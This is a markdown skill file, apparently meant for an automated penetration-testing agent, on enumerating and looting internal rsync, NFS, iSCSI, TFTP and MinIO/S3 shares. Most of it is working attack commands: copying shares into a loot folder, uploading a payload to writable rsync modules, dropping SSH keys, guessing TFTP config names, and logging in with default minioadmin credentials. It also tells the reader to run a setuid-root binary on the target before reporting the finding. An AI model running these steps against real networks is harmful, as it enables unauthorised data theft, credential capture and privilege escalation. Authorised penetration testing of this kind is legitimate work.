---
name: "storage-share-enum"
description: "Enumerate and read non-SMB storage services on an internal network - rsync daemons, NFS exports, iSCSI targets, TFTP configuration stores, MinIO/S3 buckets - and turn readable shares into credentials or backup…"
---
# Storage / share enumeration beyond SMB (rsync, NFS, iSCSI, TFTP, S3/MinIO)

SMB is the obvious share protocol; internal networks also serve files over
rsync, NFS, iSCSI, TFTP and S3-compatible stores. These are routinely world
readable and are where backups, private keys and `authorized_keys` live.

A share listing is a signal. Proof is a file you actually read (private key,
config with a password, backup archive).

## rsync (tcp/873)

```bash
rsync rsync://10.10.10.5/                 # list modules
rsync rsync://10.10.10.5/backups/         # browse one module
rsync -av --list-only rsync://10.10.10.5/backups/   # recursive listing
rsync -av rsync://10.10.10.5/backups/ /app/loot/rsync-backups/   # pull
rsync -av ./payload.sh rsync://10.10.10.5/backups/  # if writable: test only
```
Module names to try: `backups`, `backup`, `home`, `files`, `data`, `www`,
`public`, `share`, `srv`, `mnt`. Anonymously writable rsync module = SSH key
drop if the target also runs sshd with the same user/homedir.

## NFS (tcp/111 + tcp/2049)

```bash
showmount -e 10.10.10.5
rpcinfo -p 10.10.10.5
mkdir -p /app/loot/nfs && mount -t nfs -o vers=3,nolock 10.10.10.5:/export /app/loot/nfs
ls -la /app/loot/nfs && cp -r /app/loot/nfs/backups /app/loot/nfs-read/ && umount /app/loot/nfs
```
`showmount -e` output with `*` means world readable. `root_squash` is usually
on, so write tests are only relevant when the export is world-writable. For a
`no_root_squash` export, create a setuid-root binary as root inside the mount
and note it as a finding only after running it on the target.

## iSCSI (tcp/3260)

```bash
iscsiadm -m discovery -t st -p 10.10.10.5
iscsiadm -m node -T <target-iqn> -p 10.10.10.5 -l     # login (CHAP prompt -> try empty)
lsblk; fdisk -l                                        # new block device appears
```
A logged-in LUN is raw block storage: copy it into `/app/loot/lun.img` with `dd`
before mounting, then read it with `mmls`/`fls` or mount read-only.

## TFTP (udp/69)

Switches, routers and IP phones store configs in TFTP. Guessing filenames is the
whole game:

```bash
printf 'cisco.conf\nrouter.cfg\nstartup-config\nrunning-config\nswitch.cfg\nexample.cfg\n' > /tmp/tftp.txt
for f in $(cat /tmp/tftp.txt); do tftp 10.10.10.5 -m get "$f" /app/loot/tftp-$f 2>/dev/null && echo "GOT $f"; done
```
Cisco configs with `enable secret`/`snmp-server community`/`crypto isakmp key`
are high-value findings.

## MinIO / S3-compatible (tcp/9000, 9001)

```bash
curl -s http://10.10.10.5:9000/minio/health/live
curl -s -X GET "http://10.10.10.5:9000/" | head
```
If the console (9001) is up, default console creds (`minioadmin:minioadmin`)
still appear in labs; with any key pair, enumerate buckets with `aws s3 ls
--endpoint-url http://10.10.10.5:9000` if the aws CLI is available, otherwise
with signed curl requests through Python `boto3`.

## Reporting

Record: service, host, port, access level (anonymous / creds), and the concrete
file read. Classify as high when a readable file yields a credential or private
key; medium for world-readable backup data with PII; low for empty/anonymous
listings only.
